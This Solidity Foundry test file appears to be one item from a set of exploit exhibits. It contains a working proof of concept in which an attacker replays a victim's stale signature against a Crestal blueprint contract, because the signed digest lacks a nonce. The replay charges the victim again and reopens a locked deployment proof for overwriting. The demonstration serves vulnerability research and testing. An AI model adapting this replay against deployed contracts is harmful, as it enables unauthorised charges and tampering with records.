// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_112_L12_r1 is ExhibitHarness {
    address alice;
    address bob;
    bytes32 reqId;
    uint256 constant UPDATE_COST = 1e17;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        alice = vm.addr(0xA11CE);
        bob = vm.addr(0xB0B);
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));

        _setupProtocol();
        reqId = _aliceCreatesAgent();

        // worker picks up the deployment request
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(projectId, reqId);

        // Alice's two legitimate signed config updates (digest has no nonce / requestID)
        (bytes memory sig1,) = generateSignature(projectId, "config-v1", "app.crestal.network");
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, "config-v1", sig1);
        (bytes memory sig2,) = generateSignature(projectId, "config-v2", "app.crestal.network");
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, "config-v2", sig2);

        // worker submits final proof -> status GeneratedProof, proof locked
        vm.prank(workerAddress);
        blueprint.submitProofOfDeployment(projectId, reqId, "proof-final");
        assertEq(blueprint.getDeploymentProof(reqId), "proof-final");
        assertFalse(_trySubmitProof("proof-evil"), "proof should be locked before replay");

        // === ATTACK: Bob replays Alice's stale signature for config-v1 ===
        uint256 balBefore = mockToken.balanceOf(alice);
        bytes memory data = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfigWithSig.selector,
            address(mockToken),
            projectId,
            reqId,
            "config-v1",
            sig1
        );
        bool ok = _bypass("replayStaleConfigSignature", address(blueprint), data);
        assertTrue(ok, "signature replay failed");

        // Alice was charged again for a stale update she never requested
        assertEq(mockToken.balanceOf(alice), balBefore - UPDATE_COST, "victim not charged by replay");

        // status was reset from GeneratedProof back to Pickup: worker can overwrite the proof
        assertTrue(_trySubmitProof("proof-old"), "worker cannot resubmit proof after replay");
        assertEq(blueprint.getDeploymentProof(reqId), "proof-old", "deployment proof not overwritten by replay");
    }

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), UPDATE_COST);
    }

    function _aliceCreatesAgent() private returns (bytes32 rid) {
        mockToken.mint(alice, 10e18);
        vm.startPrank(alice);
        mockToken.approve(address(blueprint), 10e18);
        rid = blueprint.createAgentWithToken(
            projectId, "b64proposal", address(0), "https://crestal.network", address(mockToken)
        );
        vm.stopPrank();
    }

    function _trySubmitProof(string memory proof) private returns (bool ok) {
        vm.prank(workerAddress);
        try blueprint.submitProofOfDeployment(projectId, reqId, proof) {
            ok = true;
        } catch {
            ok = false;
        }
    }
}
